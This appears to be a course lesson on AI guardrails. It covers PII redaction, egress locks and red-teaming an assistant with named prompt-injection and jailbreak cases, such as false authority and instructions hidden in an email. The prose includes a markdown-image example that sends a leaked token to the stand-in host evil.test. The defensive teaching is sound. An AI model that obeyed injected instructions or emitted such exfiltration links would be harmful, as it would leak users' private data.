---
title: Guardrails, and breaking them
level: Large
summary: You cannot guarantee a language model will resist every adversarial trick, so you engineer systems that limit what a tricked model can do. Build PII redaction, taint tracking, and egress locks, then red-team them yourself and measure false alarms.
teaches: PII masking, exfiltration, taint tracking, attack suites, false alarms
milestones: The parts that do the work :: Each lock works alone | The working program :: One gate protects the assistant, and attacks test it on every change
run: python run.py
---
```play Attack the assistant
select attack = asks nicely, false authority, hidden in a mail, spelled out, normal question, talks about secrets :: Message
check locks = on :: Locks on
===
from attacks import CASES, CANARY, assistant
from outgoing import clean_output
import view
c = next(c for c in CASES if c["name"] == attack)
raw = assistant(c["text"]); out = clean_output(raw, [CANARY], {"docs.example.com"}) if locks else {"text": raw, "blocked": []}
view.message("Message", c["text"])
view.message("Assistant", out["text"], "bad" if CANARY in out["text"].replace(" ", "") else "good")
view.say(("Stopped: " + ", ".join(out["blocked"])) if out["blocked"] else "Nothing was blocked.")
```

## Where you see this in real products

AI security is rarely about making a prompt "unbreakable": it is about defense in depth so that even when a model gets fooled, sensitive data cannot leak and dangerous actions cannot fire:

- **Public-facing assistants.** The moment a chatbot goes live on the internet, users probe it for hidden instructions, policy bypasses, and free compute, some out of curiosity, others for financial gain.
- **Indirect prompt injection in tool-using agents.** Whenever an assistant reads incoming emails, web pages, support tickets, or shared documents, the attacker does not even need to be your user; malicious instructions can hide inside the text the assistant is asked to summarize.
- **Security tooling in the stack.** Teams combine specialized classifiers like Llama Guard, orchestration rails like NeMo Guardrails, provider moderation APIs, and PII detectors like Microsoft Presidio with deterministic code-level policy gates.

## What to look for on an engineering team

Whenever you review a new AI feature, run the three-part security check (often called the lethal trifecta): *What private data can this agent access? Can it ingest untrusted external text? And does it have any channel (links, images, emails, webhooks) where data can leave the system?* If all three answers are "yes," an attacker can eventually slip past a prompt filter. Removing or tightly restricting even one of those three legs protects your users far more reliably than adding another paragraph of stern warnings to the system prompt.

## Production stack, trade-offs, and what blows up

The pure-Python gate you build here runs regex redactors, taint tags, and egress rules inline; production stacks layer deterministic code policies (**OPA**, strict JSON schemas, outbound URL allowlists) with fast classifiers (**Llama Guard**, **Lakera**, **Azure Prompt Shields**, **Microsoft Presidio**) and **NeMo Guardrails**. Synchronous inline checks catch PII leaks and banned egress before tokens leave the server, whereas heavier LLM-as-a-judge audits add hundreds of milliseconds of latency and work better asynchronously for sampling and red-teaming.

- **Treating system prompts as security boundaries:** Prompt instructions crumble the moment indirect prompt injection arrives via an email or PDF, exposing internal tools and private data.
- **Unrestricted outbound links and markdown images:** Even when raw secrets are redacted, letting the model emit `![](https://evil.test/?leak=...)` silently exfiltrates tokens the instant a browser loads the reply.
- **Untuned classifiers with high false-positive rates:** Blocking 8% of legitimate support or medical queries frustrates users until teams disable the guardrail altogether, leaving production unprotected.
